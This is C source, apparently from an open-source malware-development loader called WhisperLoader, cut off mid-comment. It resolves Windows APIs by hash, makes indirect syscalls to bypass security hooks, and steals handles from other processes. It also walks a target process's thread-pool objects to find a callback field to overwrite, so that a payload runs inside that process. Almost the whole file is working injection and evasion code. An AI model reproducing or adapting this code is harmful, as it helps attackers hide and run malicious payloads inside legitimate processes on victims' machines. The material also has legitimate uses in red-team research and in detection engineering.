// Copyright 2026 MalDev Academy
// WhisperLoader - Licensed under the Apache License, Version 2.0 (the "License")
// https://github.com/Maldev-Academy/WhisperLoader

#include "Common.h"

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// Compiler Configuration
//
// SPAWN_HARDENED_CHILDREN, TNC_WAIT_TIMEOUT_MS, WL_DEBUG and every helper switch live in Generated.h:
// whispergen.py bakes them per build (--no-harden, --timeout, --debug, --anti-*, --unhook-ntdll, --sleep-base).
//

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// Global Variables

API_IMPORTS         g_WinAPIs           = { 0 };
NT_SYSCALLS         g_Syscalls          = { 0 };
TP_INJECT_TARGET    g_tpInjectTarget    = { 0 };

#if WL_IS_DLL
HMODULE             g_hSelf             = NULL;      // DLL form: our own base (a DLL is not the process image)
#endif

//
// Bounded wide append: copies pwszSrc at the cursor and advances it; FALSE when it does not fit.
//
static BOOL WlCatW(IN OUT PWSTR* ppwszDst, IN OUT PSIZE_T pcchLeft, IN PCWSTR pwszSrc)
{
    SIZE_T  cch = wcslen(pwszSrc);

    if (cch >= *pcchLeft)
        return FALSE;

    memcpy(*ppwszDst, pwszSrc, cch * sizeof(WCHAR));
    *ppwszDst  += cch;
    *pcchLeft  -= cch;
    return TRUE;
}

//
// Pointer past the last L'\\' of a path (or the path itself when it has no separator).
//
#if WL_AUTOSTART
static PWSTR WlBaseNameW(IN PWSTR pwszPath)
{
    PWSTR   pwszSlash = wcsrchr(pwszPath, L'\\');

    return pwszSlash ? pwszSlash + 1 : pwszPath;
}
#endif


// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==

#pragma region Initialization & Cleanup

//
// Resolve every ntdll/kernel32 import by CRC-32B hash, initialize every indirect
// syscall, and probe the three per-kind Tpp*CleanupGroupMemberVFuncs RVAs. Called
// once from WlInitialize before any role dispatch.
//
static BOOL InitializeFunctionsGlobal()
{
    HMODULE hKernel32Module = NULL;
    HMODULE hNtdllModule    = NULL;
    DWORD   dwTppIoRva      = 0x00;
    DWORD   dwTppAlpcRva    = 0x00;
    DWORD   dwTppJobRva     = 0x00;

    if (!(hKernel32Module = GetModuleHandleH(WLH_KERNEL32DLL)) || !(hNtdllModule = GetModuleHandleH(WLH_NTDLLDLL)))
    {
        DBG("[!] GetModuleHandleH Failed To Resolve KERNEL32/NTDLL");
        return FALSE;
    }

#define RESOLVE_IMPORT(MODULE, FIELD, HASH)                                             \
    do {                                                                                \
        g_WinAPIs.FIELD = (PVOID)GetProcAddressH((MODULE), (HASH));                     \
        if (!g_WinAPIs.FIELD) {                                                         \
            DBG("[!] GetProcAddressH Failed To Resolve " #FIELD);                       \
            return FALSE;                                                               \
        }                                                                               \
    } while (0)

#define RESOLVE_SYSCALL(FIELD, HASH)                                                    \
    do {                                                                                \
        if (!InitializeIndirectSyscall((HASH), &g_Syscalls.FIELD)) {                    \
            DBG("[!] InitializeIndirectSyscall Failed For " #FIELD);                    \
            return FALSE;                                                               \
        }                                                                               \
    } while (0)

    // --- kernel32 exports ---
    RESOLVE_IMPORT(hKernel32Module, pGetThreadDescription,         WLH_GETTHREADDESCRIPTION);

    // --- ntdll Rtl helpers ---
    RESOLVE_IMPORT(hNtdllModule,    pRtlFillMemory,                WLH_RTLFILLMEMORY);
    RESOLVE_IMPORT(hNtdllModule,    pRtlMoveMemory,                WLH_RTLMOVEMEMORY);
    RESOLVE_IMPORT(hNtdllModule,    pRtlCreateProcessParametersEx, WLH_RTLCREATEPROCESSPARAMETERSEX);
    RESOLVE_IMPORT(hNtdllModule,    pRtlDestroyProcessParameters,  WLH_RTLDESTROYPROCESSPARAMETERS);
    RESOLVE_IMPORT(hNtdllModule,    pRtlFreeHeap,                 WLH_RTLFREEHEAP);

    // --- ntdll Nt (Called Via APCs) ---
    RESOLVE_IMPORT(hNtdllModule,    pNtSetEvent,                   WLH_NTSETEVENT);
    RESOLVE_IMPORT(hNtdllModule,    pNtClose,                      WLH_NTCLOSE);

    // --- ntdll Tp non-syscall exports ---
    RESOLVE_IMPORT(hNtdllModule,    pTpAllocIoCompletion,          WLH_TPALLOCIOCOMPLETION);
    RESOLVE_IMPORT(hNtdllModule,    pTpAllocAlpcCompletion,        WLH_TPALLOCALPCCOMPLETION);
    RESOLVE_IMPORT(hNtdllModule,    pTpAllocJobNotification,       WLH_TPALLOCJOBNOTIFICATION);
    RESOLVE_IMPORT(hNtdllModule,    pTpReleaseIoCompletion,        WLH_TPRELEASEIOCOMPLETION);
    RESOLVE_IMPORT(hNtdllModule,    pTpReleaseAlpcCompletion,      WLH_TPRELEASEALPCCOMPLETION);
    RESOLVE_IMPORT(hNtdllModule,    pTpReleaseJobNotification,     WLH_TPRELEASEJOBNOTIFICATION);

    // --- Indirect syscalls ---
    RESOLVE_SYSCALL(ntOpenProcess,                   WLH_NTOPENPROCESS);
    RESOLVE_SYSCALL(ntQuerySystemInformation,        WLH_NTQUERYSYSTEMINFORMATION);
    RESOLVE_SYSCALL(ntOpenThread,                    WLH_NTOPENTHREAD);
    RESOLVE_SYSCALL(ntQueryInformationProcess,       WLH_NTQUERYINFORMATIONPROCESS);
    RESOLVE_SYSCALL(ntClose,                         WLH_NTCLOSE);
    RESOLVE_SYSCALL(ntQueryVirtualMemory,            WLH_NTQUERYVIRTUALMEMORY);
    RESOLVE_SYSCALL(ntAllocateVirtualMemory,         WLH_NTALLOCATEVIRTUALMEMORY);
    RESOLVE_SYSCALL(ntQueueApcThread,                WLH_NTQUEUEAPCTHREAD);
    RESOLVE_SYSCALL(ntProtectVirtualMemory,          WLH_NTPROTECTVIRTUALMEMORY);
    RESOLVE_SYSCALL(ntCreateUserProcess,             WLH_NTCREATEUSERPROCESS);
    RESOLVE_SYSCALL(ntAlertThread,                   WLH_NTALERTTHREAD);
    RESOLVE_SYSCALL(ntSetInformationThread,          WLH_NTSETINFORMATIONTHREAD);
    RESOLVE_SYSCALL(ntReadVirtualMemory,             WLH_NTREADVIRTUALMEMORY);
    RESOLVE_SYSCALL(ntCreateEvent,                   WLH_NTCREATEEVENT);
    RESOLVE_SYSCALL(ntDuplicateObject,               WLH_NTDUPLICATEOBJECT);
    RESOLVE_SYSCALL(ntWaitForSingleObject,           WLH_NTWAITFORSINGLEOBJECT);
    RESOLVE_SYSCALL(ntSetIoCompletion,               WLH_NTSETIOCOMPLETION);
    RESOLVE_SYSCALL(ntQueryInformationWorkerFactory, WLH_NTQUERYINFORMATIONWORKERFACTORY);
    RESOLVE_SYSCALL(ntQueryInformationThread,        WLH_NTQUERYINFORMATIONTHREAD);

    RESOLVE_SYSCALL(ntCreateNamedPipeFile,           WLH_NTCREATENAMEDPIPEFILE);
    RESOLVE_SYSCALL(ntCreateJobObject,               WLH_NTCREATEJOBOBJECT);
    RESOLVE_SYSCALL(ntAlpcCreatePort,                WLH_NTALPCCREATEPORT);

    RESOLVE_SYSCALL(ntFreeVirtualMemory,              WLH_NTFREEVIRTUALMEMORY);
    RESOLVE_SYSCALL(ntDelayExecution,                 WLH_NTDELAYEXECUTION);
    RESOLVE_SYSCALL(ntGetContextThread,               WLH_NTGETCONTEXTTHREAD);
    RESOLVE_SYSCALL(ntOpenFile,                       WLH_NTOPENFILE);
    RESOLVE_SYSCALL(ntQueryVolumeInformationFile,     WLH_NTQUERYVOLUMEINFORMATIONFILE);
    RESOLVE_SYSCALL(ntOpenSymbolicLinkObject,         WLH_NTOPENSYMBOLICLINKOBJECT);
    RESOLVE_SYSCALL(ntQuerySymbolicLinkObject,        WLH_NTQUERYSYMBOLICLINKOBJECT);
    RESOLVE_SYSCALL(ntCreateIoCompletion,            WLH_NTCREATEIOCOMPLETION);
    RESOLVE_SYSCALL(ntCreateWorkerFactory,           WLH_NTCREATEWORKERFACTORY);
    RESOLVE_SYSCALL(ntOpenProcessToken,              WLH_NTOPENPROCESSTOKEN);
    RESOLVE_SYSCALL(ntQueryInformationToken,         WLH_NTQUERYINFORMATIONTOKEN);

#undef RESOLVE_IMPORT
#undef RESOLVE_SYSCALL

    // Fetch the three per-kind Tpp*CleanupGroupMemberVFuncs RVAs at runtime, these are unexported and are build-specific.
    // These were hardcoded constants in the https://github.com/Maldev-Academy/TpDirectCallbackHijack project
    dwTppIoRva   = GetTppIopCleanupGroupMemberVFuncsRva(hNtdllModule);
    dwTppAlpcRva = GetTppAlpcpCleanupGroupMemberVFuncsRva(hNtdllModule);
    dwTppJobRva  = GetTppJobpCleanupGroupMemberVFuncsRva(hNtdllModule);

    if (!dwTppIoRva || !dwTppAlpcRva || !dwTppJobRva)
    {
        DBG("[!] One Or More Tpp*CleanupGroupMemberVFuncs Probes Failed");
        return FALSE;
    }

    DBG("[v] TppIopCleanupGroupMemberVFuncs   RVA: 0x%.8X", (UINT)(dwTppIoRva));
    DBG("[v] TppAlpcpCleanupGroupMemberVFuncs RVA: 0x%.8X", (UINT)(dwTppAlpcRva));
    DBG("[v] TppJobpCleanupGroupMemberVFuncs  RVA: 0x%.8X", (UINT)(dwTppJobRva));

    g_WinAPIs.pTppIopCleanupGroupMemberVFuncs   = (PVOID)((PBYTE)hNtdllModule + dwTppIoRva);
    g_WinAPIs.pTppAlpcpCleanupGroupMemberVFuncs = (PVOID)((PBYTE)hNtdllModule + dwTppAlpcRva);
    g_WinAPIs.pTppJobpCleanupGroupMemberVFuncs  = (PVOID)((PBYTE)hNtdllModule + dwTppJobRva);

    return TRUE;
}

#pragma endregion   // Initialization & Cleanup

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==

#pragma region Pool Object Walker

//
// FindPoolObjectInTargetPool helper
// 
// Read 8 bytes out of the target's address space.
//
static BOOL ReadRemoteQword(IN HANDLE hProcess, IN PVOID pRemoteAddress, OUT PULONGLONG pOutValue)
{
    SIZE_T      cbNumberOfBytesRead     = 0x00;
    NTSTATUS    ntStatus                = STATUS_SUCCESS;

    // Run NtReadVirtualMemory
    INITIALIZE_SYSCALL(g_Syscalls.ntReadVirtualMemory);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(hProcess, pRemoteAddress, pOutValue, (ULONG_PTR)sizeof(ULONGLONG), &cbNumberOfBytesRead);
    if (!NT_SUCCESS(ntStatus) || cbNumberOfBytesRead != sizeof(ULONGLONG))
    {
        DBG("[!] NtReadVirtualMemory Failed With Error: 0x%.8X", (UINT)(ntStatus));
        DBG("[i] NtReadVirtualMemory Read %lu/%lu @ 0x%p", (ULONG)(cbNumberOfBytesRead), (ULONG)(sizeof(ULONGLONG)), pRemoteAddress);
        return FALSE;
    }
    return TRUE;
}

//
// Walk the target's TP_POOL.PoolObjectList looking for a TP_IO, TP_ALPC or
// TP_JOB (identified by matching its CleanupGroupMember.VFuncs pointer against
// the three per-kind TppXpCleanupGroupMemberVFuncs tables). First match of any
// kind wins.
//
// On success, writes only the pool-object fields of g_tpInjectTarget:
// TpObjectFound, pOuterBase, pTpDirectVA (i.e., KeyContext for NtSetIoCompletion),
// pTpDirectCallbackVA (the 8-byte field the Flipper patches), and
// pOriginalCallback (patched into the restore stub's data slot).
//
// FindPoolObjectInTargetPool is called by FindTpInjectTargetProcess.
//
static BOOL FindPoolObjectInTargetPool(IN HANDLE hProcess, IN PVOID pTpPoolVA)
{
    ULONGLONG       ullPoolListHeadVA           = 0x00,
                    ullWalkCursorVA             = 0x00,
                    ullNextFlinkVA              = 0x00,
                    ullCurrentCgmBaseVA         = 0x00,
                    ullCurrentCgmVFuncs         = 0x00,
                    ullFoundOuterBaseVA         = 0x00,
                    ullFoundDirectVA            = 0x00,
                    ullTpDirectCallbackFieldVA  = 0x00,
                    ullOriginalCallbackValue    = 0x00;
    PVOID           pPoolObjectListHead         = NULL;
    ULONG           uWalkIterations             = 0x00,
                    uCgmOffsetInOuter           = 0x00,
                    uDirectOffsetInOuter        = 0x00;
    TP_OBJECT_KIND  Kind                        = TpObjectKindNone;

    if (!hProcess || !pTpPoolVA)
        return FALSE;

    // Reset only the pool-object fields; leave process/thread state alone.
    g_tpInjectTarget.TpObjectFound       = TpObjectKindNone;
    g_tpInjectTarget.pOuterBase          = NULL;
    g_tpInjectTarget.pTpDirectVA         = NULL;
    g_tpInjectTarget.pTpDirectCallbackVA = NULL;
    g_tpInjectTarget.pOriginalCallback   = NULL;

    pPoolObjectListHead = (PVOID)((ULONG_PTR)pTpPoolVA + offsetof(TP_POOL, PoolObjectList));
    ullPoolListHeadVA   = (ULONGLONG)(ULONG_PTR)pPoolObjectListHead;

    if (!ReadRemoteQword(hProcess, pPoolObjectListHead, &ullNextFlinkVA))
        return FALSE;

    DBG("[i] Walking PoolObjectList @ 0x%p (First Flink=0x%p)",
        pPoolObjectListHead, (PVOID)(ULONG_PTR)ullNextFlinkVA);

    ullWalkCursorVA = ullNextFlinkVA;

    while (ullWalkCursorVA != 0x00 && ullWalkCursorVA != ullPoolListHeadVA && uWalkIterations < POOL_OBJECT_LIST_MAX_ITER)
    {
        // Each PoolObjectList node is a LIST_ENTRY embedded inside a
        // TPP_CLEANUP_GROUP_MEMBER. Back up to the CGM base to read its
        // VFuncs pointer and identify what kind of outer object this is.
        ullCurrentCgmBaseVA = ullWalkCursorVA - offsetof(TPP_CLEANUP_GROUP_MEMBER, PoolObjectLinks);

        if (!ReadRemoteQword(hProcess, (PVOID)(ullCurrentCgmBaseVA + offsetof(TPP_CLEANUP_GROUP_MEMBER, VFuncs)), &ullCurrentCgmVFuncs))
            return FALSE;

        // Match the CGM's VFuncs pointer against the three per-kind tables
        // (resolved at init time via GetTpp*pCleanupGroupMemberVFuncsRva).
        // The match tells us which outer type this node belongs to and gives
        // us the offsets to walk back out to the containing TP_<kind>.
        Kind = TpObjectKindNone;
        if (ullCurrentCgmVFuncs == (ULONGLONG)(ULONG_PTR)g_WinAPIs.pTppIopCleanupGroupMemberVFuncs)
        {
            Kind                 = TpObjectKindIo;
            uCgmOffsetInOuter    = offsetof(TP_IO,   CleanupGroupMember);
            uDirectOffsetInOuter = offsetof(TP_IO,   Direct);
        }
        else if (ullCurrentCgmVFuncs == (ULONGLONG)(ULONG_PTR)g_WinAPIs.pTppAlpcpCleanupGroupMemberVFuncs)
        {
            Kind                 = TpObjectKindAlpc;
            uCgmOffsetInOuter    = offsetof(TP_ALPC, CleanupGroupMember);
            uDirectOffsetInOuter = offsetof(TP_ALPC, Direct);
        }
        else if (ullCurrentCgmVFuncs == (ULONGLONG)(ULONG_PTR)g_WinAPIs.pTppJobpCleanupGroupMemberVFuncs)
        {
            Kind                 = TpObjectKindJob;
            uCgmOffsetInOuter    = offsetof(TP_JOB,  CleanupGroupMember);
            uDirectOffsetInOuter = offsetof(TP_JOB,  Direct);
        }

        if (Kind != TpObjectKindNone)
        {
            // Walk from the CGM to the outer object, then to its embedded
            // TP_DIRECT, then to TP_DIRECT.Callback (the 8-byte field the
            // Flipper patches). One extra remote read captures the current
            // Callback so the restore stub can put it back before the user
            // payload runs.
            ullFoundOuterBaseVA        = ullCurrentCgmBaseVA - uCgmOffsetInOuter;
            ullFoundDirectVA           = ullFoundOuterBaseVA + uDirectOffsetInOuter;
            ullTpDirectCallbackFieldVA = ullFoundDirectVA + offsetof(TP_DIRECT, Callback);

            if (!ReadRemoteQword(hProcess, (PVOID)ullTpDirectCallbackFieldVA, &ullOriginalCallbackValue))
                return FALSE;

            g_tpInjectTarget.TpObjectFound       = Kind;
            g_tpInjectTarget.pOuterBase          = (PVOID)ullFoundOuterBaseVA;
            g_tpInjectTarget.pTpDirectVA         = (PVOID)ullFoundDirectVA;
            g_tpInjectTarget.pTpDirectCallbackVA = (PVOID)ullTpDirectCallbackFieldVA;
            g_tpInjectTarget.pOriginalCallback   = (PVOID)ullOriginalCallbackValue;

            DBG("[+] Found %s @ 0x%p (Iterations %lu); &TP_DIRECT.Callback=0x%p; OriginalCallback=0x%p",
                (Kind == TpObjectKindIo)   ? "TP_IO"   :
                (Kind == TpObjectKindAlpc) ? "TP_ALPC" :
                                             "TP_JOB",
                (PVOID)(ULONG_PTR)ullFoundOuterBaseVA,
                uWalkIterations,
                (PVOID)(ULONG_PTR)ullTpDirectCallbackFieldVA,
                (PVOID)(ULONG_PTR)ullOriginalCallbackValue);

            return TRUE;
        }

        // Not a kind we care about; advance to the next PoolObjectList node.
        if (!ReadRemoteQword(hProcess, (PVOID)ullWalkCursorVA, &ullNextFlinkVA))
            return FALSE;

        ullWalkCursorVA = ullNextFlinkVA;
        uWalkIterations++;
    }

    DBG("[-] Walked %lu PoolObjectList Node(s). No TP_IO / TP_ALPC / TP_JOB Was Found", uWalkIterations);
    return FALSE;
}

#pragma endregion   // Pool Object Walker

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==

#pragma region Target Discovery

//
// FindTpInjectTargetProcess helper.
// 
// Scan a cached SystemExtendedHandleInformation buffer, from entry *puNextIndex on, for the first handle in
// dwTargetPid whose kernel type index matches usTypeIndex, and duplicate it into our own process with OBJ_INHERIT
// so it can chain through PS_ATTRIBUTE_HANDLE_LIST down to the Writer (and then on to Flipper). *puNextIndex
// leaves at the entry after that handle's, so a later call with the same cursor gets the next one.
//
static HANDLE StealHandleOfIndexType(IN PSYSTEM_HANDLE_INFORMATION_EX pHandles, IN HANDLE hTargetProcess, IN DWORD dwTargetPid, IN USHORT usTypeIndex, IN OUT PULONG_PTR puNextIndex)
{
    PSYSTEM_HANDLE_TABLE_ENTRY_INFO_EX  pEntry      = NULL;
    HANDLE                              hStolen     = NULL;
    NTSTATUS                            ntStatus    = STATUS_SUCCESS;

    if (!pHandles || !hTargetProcess || !dwTargetPid)
        return NULL;

    for (ULONG_PTR i = *puNextIndex; i < pHandles->NumberOfHandles; i++)
    {
        pEntry = &pHandles->Handles[i];

        if ((DWORD)(ULONG_PTR)pEntry->UniqueProcessId != dwTargetPid)
            continue;

        if (pEntry->ObjectTypeIndex != usTypeIndex)
            continue;

        *puNextIndex = i + 1;                                                  // a later call starts past this handle, usable or not

        INITIALIZE_SYSCALL(g_Syscalls.ntDuplicateObject);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(
            hTargetProcess,                                                 // SourceProcessHandle
            (HANDLE)pEntry->HandleValue,                                    // SourceHandle 
            NtCurrentProcess(),                                             // TargetProcessHandle
            &hStolen,                                                       // TargetHandle 
            (ULONG_PTR)0x00,                                                // DesiredAccess 
            (ULONG_PTR)OBJ_INHERIT,                                         // HandleAttributes - Must be inheritable because we are handing it to the child processes
            (ULONG_PTR)DUPLICATE_SAME_ACCESS);

        if (NT_SUCCESS(ntStatus) && hStolen)
        {
            return hStolen;
        }

        hStolen = NULL;
    }

    return NULL;
}

//
// FindTpInjectTargetProcess helper.
//
// nt!ObTypeIndexTable slots differ between Windows builds (the enum in InternalStructures.h is one build's
// table). Create one IoCompletion and one TpWorkerFactory in this process, then read the type index of our
// own two handles back from the system handle table. FALSE: the caller keeps the defaults.
//
#ifndef IO_COMPLETION_ALL_ACCESS
#define IO_COMPLETION_ALL_ACCESS                   (STANDARD_RIGHTS_REQUIRED | SYNCHRONIZE | 0x3)
#endif
static BOOL WlQueryTypeIndexes(OUT PUSHORT pusWorkerFactory, OUT PUSHORT pusIoCompletion)
{
    PSYSTEM_HANDLE_INFORMATION_EX   pHandles           = NULL;
    HANDLE                          hIoCompletion       = NULL;
    HANDLE                          hWorkerFactory      = NULL;
    DWORD                           dwSelfPid           = NtCurrentProcessId();
    USHORT                          usWorkerFactory     = 0,
                                    usIoCompletion      = 0;
    NTSTATUS                        ntStatus            = STATUS_UNSUCCESSFUL;
    BOOL                            bResult             = FALSE;

    INITIALIZE_SYSCALL(g_Syscalls.ntCreateIoCompletion);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hIoCompletion, (ULONG_PTR)IO_COMPLETION_ALL_ACCESS, NULL, (ULONG_PTR)0);

    if (NT_SUCCESS(ntStatus))
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntCreateWorkerFactory);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hWorkerFactory, (ULONG_PTR)THREAD_ALL_ACCESS, NULL, hIoCompletion, NtCurrentProcess(),
                                            NULL, NULL, (ULONG_PTR)0, (SIZE_T)0, (SIZE_T)0);
    }

    if (NT_SUCCESS(ntStatus) && hIoCompletion && hWorkerFactory &&
        RunNtQuerySystemInformation((PVOID*)&pHandles, SystemExtendedHandleInformation))
    {
        for (ULONG_PTR i = 0; i < pHandles->NumberOfHandles; i++)
        {
            PSYSTEM_HANDLE_TABLE_ENTRY_INFO_EX pEntry = &pHandles->Handles[i];

            if ((DWORD)(ULONG_PTR)pEntry->UniqueProcessId != dwSelfPid)
                continue;

            if (pEntry->HandleValue == (ULONG_PTR)hWorkerFactory)
                usWorkerFactory = pEntry->ObjectTypeIndex;
            else if (pEntry->HandleValue == (ULONG_PTR)hIoCompletion)
                usIoCompletion = pEntry->ObjectTypeIndex;
        }

        // The caller's defaults survive an answer that is only half there
        if (usWorkerFactory && usIoCompletion)
        {
            *pusWorkerFactory = usWorkerFactory;
            *pusIoCompletion  = usIoCompletion;
            bResult = TRUE;
        }
    }

    if (!bResult)
    {
        DBG("[!] Object Type Index Resolution Failed With Error: 0x%.8X%s", (UINT)(ntStatus),
            NT_SUCCESS(ntStatus) ? " (our own two handles were not both found in the table)" : "");
    }

    if (hWorkerFactory)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntClose);
        (VOID)INVOKE_SYSCALL(hWorkerFactory);
    }

    if (hIoCompletion)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntClose);
        (VOID)INVOKE_SYSCALL(hIoCompletion);
    }

    if (pHandles)
        WlFreeLocal(pHandles, 0);

    return bResult;
}

#if WL_INTERACTIVE
//
// --interactive rule 2: a process outside an app container at exactly medium integrity is a desktop program of
// the signed-in user: it can show windows on the session's desktop and start a program for it. Elevated and
// system processes (which an elevated loader could open) are left alone. Fail closed on unreadable tokens.
//
#define WL_TOKEN_QUERY                        0x0008
#define WL_TOKEN_INTEGRITY_LEVEL              25      // TOKEN_INFORMATION_CLASS
#define WL_TOKEN_IS_APP_CONTAINER             29
#define WL_SECURITY_MANDATORY_MEDIUM_RID      0x00002000
#define WL_SECURITY_MANDATORY_HIGH_RID        0x00003000
static BOOL WlCanShowUi(IN HANDLE hProcess)
{
    HANDLE          hToken          = NULL;
    ULONG           uIsAppContainer = 1;
    ULONG           uRet            = 0;
    ULONGLONG       Buf[8]          = { 0 };             // TOKEN_MANDATORY_LABEL followed by its SID
    PVOID           pSid            = NULL;
    NTSTATUS        ntStatus;
    BOOL            bResult         = FALSE;

    INITIALIZE_SYSCALL(g_Syscalls.ntOpenProcessToken);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(hProcess, (ULONG_PTR)WL_TOKEN_QUERY, &hToken);
    if (!NT_SUCCESS(ntStatus))
        return FALSE;

    INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationToken);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(hToken, (ULONG_PTR)WL_TOKEN_IS_APP_CONTAINER, &uIsAppContainer, (ULONG_PTR)sizeof(uIsAppContainer), &uRet);

    if (NT_SUCCESS(ntStatus) && !uIsAppContainer)
    {
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hToken, (ULONG_PTR)WL_TOKEN_INTEGRITY_LEVEL, Buf, (ULONG_PTR)sizeof(Buf), &uRet);
        if (NT_SUCCESS(ntStatus))
        {
            PUCHAR  pucSid      = NULL;
            UCHAR   ucSubAuths  = 0;

            memcpy(&pSid, Buf, sizeof(pSid));                                // Label.Sid (the struct's first field)
            pucSid     = (PUCHAR)pSid;
            ucSubAuths = pucSid ? pucSid[1] : 0;                             // SID.SubAuthorityCount
            if (ucSubAuths)
            {
                ULONG ulIntegrityRid = *(PULONG)(pucSid + 8 + 4 * (ucSubAuths - 1));   // last sub-authority = integrity level
                bResult = (ulIntegrityRid >= WL_SECURITY_MANDATORY_MEDIUM_RID && ulIntegrityRid < WL_SECURITY_MANDATORY_HIGH_RID) ? TRUE : FALSE;
            }
        }
    }

    INITIALIZE_SYSCALL(g_Syscalls.ntClose);
    (VOID)INVOKE_SYSCALL(hToken);
    return bResult;
}
#endif


//
// FindTpInjectTargetProcess helper.
// 
// Pulls three fields out of a stolen TpWorkerFactory handle via
// NtQueryInformationWorkerFactory(WorkerFactoryBasicInformation):
//
//   - StartParameter : VA of the target's _TP_POOL (what FindPoolObjectInTargetPool walks).
//   - ProcessId      : the PID the factory is bound to; sanity check against the PID we
//                      stole the handle from, so we don't end up walking a TP_POOL that
//                      belongs to a different process's address space.
//   - StartRoutine   : ntdll!TppWorkerThread. Identity marker used downstream to distinguish
//                      a real TPP worker from other WrQueue dwellers (e.g. .NET
//                      PortableThreadPool.IOCompletionPoller) whose kernel wait is not
//                      alertable and will never drain our APCs.
//
static BOOL QueryWorkerFactoryStartParameter(IN HANDLE hFactory, OUT PVOID* ppTpPoolVA, OUT PDWORD pdwFactoryPid, OUT PVOID* ppStartRoutine)
{
    WORKER_FACTORY_BASIC_INFORMATION    Info        = { 0 };
    ULONG                               uReturned   = 0x00;
    NTSTATUS                            ntStatus    = STATUS_SUCCESS;

    if (!hFactory || !ppTpPoolVA || !pdwFactoryPid || !ppStartRoutine)
        return FALSE;

    INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationWorkerFactory);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(hFactory, (ULONG_PTR)WorkerFactoryBasicInformation, &Info, (ULONG_PTR)sizeof(Info), &uReturned);
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtQueryInformationWorkerFactory Failed With Error: 0x%.8X", (UINT)(ntStatus));
        return FALSE;
    }

    *ppTpPoolVA     = Info.StartParameter;
    *pdwFactoryPid  = (DWORD)(ULONG_PTR)Info.ProcessId;
    *ppStartRoutine = Info.StartRoutine;

    DBG("[i] WorkerFactory 0x%p: PID=%lu, TP_POOL=0x%p, StartRoutine=0x%p",
        hFactory, (DWORD)(ULONG_PTR)Info.ProcessId, Info.StartParameter, Info.StartRoutine);
    /*
    DBG("[v] Workers: Total=%lu Waiting=%lu Pending=%lu; Bounds=%lu..%lu",
        Info.TotalWorkerCount, Info.WaitingWorkerCount, Info.PendingWorkerCount, Info.ThreadMinimum, Info.ThreadMaximum);

    DBG("[v] Flags: Paused=%u Shutdown=%u MayCreate=%u BindingCount=%lu",
        (UINT)Info.Paused, (UINT)Info.Shutdown, (UINT)Info.MayCreate, Info.BindingCount);
    */

    return (Info.StartParameter != NULL) ? TRUE : FALSE;
}

//
// FindTpInjectTargetProcess helper.
// 
// Confirm that an opened thread handle actually belongs to a Win32 TPP
// worker (ntdll!TppWorkerThread), as opposed to e.g. a .NET
// PortableThreadPool.IOCompletionPoller thread.
//
// Both sit in ThreadState=Waiting / WaitReason=WrQueue (both wait on a
// KQUEUE), so the snapshot can't tell them
// apart, but only the TPP worker's kernel wait (NtWaitForWorkViaWorkerFactory) is alertable.
// 
// Managed pollers call NtRemoveIoCompletionEx(Alertable=FALSE) and will
// never drain queued user APCs, so our chain hangs forever on them.
//
// NtQueryInformationThread(ThreadQuerySetWin32StartAddress) returns the start
// address the kernel stored at thread creation time. For a TPP worker that is
// ntdll!TppWorkerThread, identical to the StartRoutine from
// WORKER_FACTORY_BASIC_INFORMATION (which is fetched when QueryWorkerFactoryStartParameter is called).
//
static BOOL IsThreadTppWorker(IN HANDLE hThread, IN PVOID pExpectedStartRoutine, OUT PVOID* ppActualStartAddress OPTIONAL)
{
    PVOID       pActualStart    = NULL;
    ULONG       uReturned       = 0x00;
    NTSTATUS    ntStatus        = STATUS_SUCCESS;

    if (!hThread || !pExpectedStartRoutine)
        return FALSE;

    INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationThread);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread, (ULONG_PTR)ThreadQuerySetWin32StartAddress, &pActualStart, (ULONG_PTR)sizeof(pActualStart), &uReturned);
    if (!NT_SUCCESS(ntStatus) || uReturned != sizeof(pActualStart))
    {
        DBG("[!] NtQueryInformationThread [ThreadQuerySetWin32StartAddress] Failed With Error: 0x%.8X", (UINT)(ntStatus));
        return FALSE;
    }

    if (ppActualStartAddress)
        *ppActualStartAddress = pActualStart;

    return (pActualStart == pExpectedStartRoutine) ? TRUE : FALSE;
}


//
// Scans the system for a candidate that satisfies all of the following:
//   (a) is 64-bit (not WoW64)
//   (b) matches the generated selection rules (WL_TARGET_HASHES / WL_EXCLUDE_HASHES: hashed base image names)
//   (c) has at least one parked pool worker (ThreadState == Waiting && WaitReason == WrQueue)
//   (d) can be opened with process inject rights
//   (e) exposes a TpWorkerFactory handle we can duplicate (so we can get its TP_POOL VA)
